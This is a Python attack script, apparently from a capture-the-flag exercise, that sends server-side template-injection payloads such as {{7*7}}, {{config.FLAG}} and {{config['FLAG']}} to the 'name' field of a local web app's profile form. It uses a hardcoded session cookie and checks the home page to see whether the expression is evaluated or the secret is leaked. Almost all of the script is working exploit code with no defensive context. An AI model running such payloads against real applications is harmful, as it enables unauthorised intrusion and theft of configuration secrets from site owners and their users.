import requests

TARGET = "http://127.0.0.1:32789"
PROFILE_URL = TARGET + "/profile"
HOME_URL = TARGET + "/home"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def submit_and_check(name_payload):
    """Submit payload to /profile, follow redirect to /home, return (profile_status, home_body)"""
    data = BASE_DATA.copy()
    data["name"] = name_payload
    try:
        # Step 1: POST to /profile (don't follow redirect)
        r1 = requests.post(PROFILE_URL, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        profile_status = r1.status_code
        
        # Step 2: If redirected, GET /home to check echo
        if profile_status == 302:
            r2 = requests.get(HOME_URL, cookies=COOKIE, timeout=10)
            return profile_status, r2.text
        else:
            return profile_status, r1.text
    except Exception as e:
        print(f"[!] Error: {e}")
        return None, None

# Test 1: Baseline - normal name
print("[*] Test 1: Baseline (normal name)")
status, body = submit_and_check("John")
print(f"  Profile status: {status}")
if "Welcome" in body:
    import re
    m = re.search(r'Welcome\s+(.+?)\s+Doe', body)
    if m:
        print(f"  Home echo: '{m.group(1)}'")
    else:
        print(f"  Home body snippet: {body[:500]}")

# Test 2: {{config.FLAG}} - direct output
print("\n[*] Test 2: {{config.FLAG}}")
status, body = submit_and_check("{{config.FLAG}}")
print(f"  Profile status: {status}")
if "Welcome" in body:
    import re
    m = re.search(r'Welcome\s+(.+?)\s+Doe', body)
    if m:
        echoed = m.group(1)
        print(f"  Home echo: '{echoed}'")
        if echoed and echoed != "{{config.FLAG}}" and not echoed.startswith("{{"):
            print(f"\n[+] FLAG FOUND VIA DIRECT ECHO: {echoed}")
        elif echoed == "{{config.FLAG}}":
            print("  [-] Raw template string echoed (not rendered)")
        else:
            print(f"  [?] Unexpected echo value")
    else:
        print(f"  Home body snippet: {body[:500]}")

# Test 3: {{config.FLAG|string}} - force string conversion
print("\n[*] Test 3: {{config.FLAG|string}}")
status, body = submit_and_check("{{config.FLAG|string}}")
print(f"  Profile status: {status}")
if "Welcome" in body:
    import re
    m = re.search(r'Welcome\s+(.+?)\s+Doe', body)
    if m:
        echoed = m.group(1)
        print(f"  Home echo: '{echoed}'")
        if echoed and echoed != "{{config.FLAG|string}}" and not echoed.startswith("{{"):
            print(f"\n[+] FLAG FOUND: {echoed}")

# Test 4: {{config['FLAG']}} - bracket notation
print("\n[*] Test 4: {{config['FLAG']}}")
status, body = submit_and_check("{{config['FLAG']}}")
print(f"  Profile status: {status}")
if "Welcome" in body:
    import re
    m = re.search(r'Welcome\s+(.+?)\s+Doe', body)
    if m:
        echoed = m.group(1)
        print(f"  Home echo: '{echoed}'")
        if echoed and echoed != "{{config['FLAG']}}" and not echoed.startswith("{{"):
            print(f"\n[+] FLAG FOUND: {echoed}")

# Test 5: Check if the value is stored literally or rendered
# Submit a known computed expression
print("\n[*] Test 5: {{7*7}} (computation check)")
status, body = submit_and_check("{{7*7}}")
print(f"  Profile status: {status}")
if "Welcome" in body:
    import re
    m = re.search(r'Welcome\s+(.+?)\s+Doe', body)
    if m:
        echoed = m.group(1)
        print(f"  Home echo: '{echoed}'")
        if echoed == "49":
            print("  [+] Expressions ARE computed on display!")
        elif echoed == "{{7*7}}":
            print("  [-] Expressions stored literally (not computed)")

print("\n[*] Done")
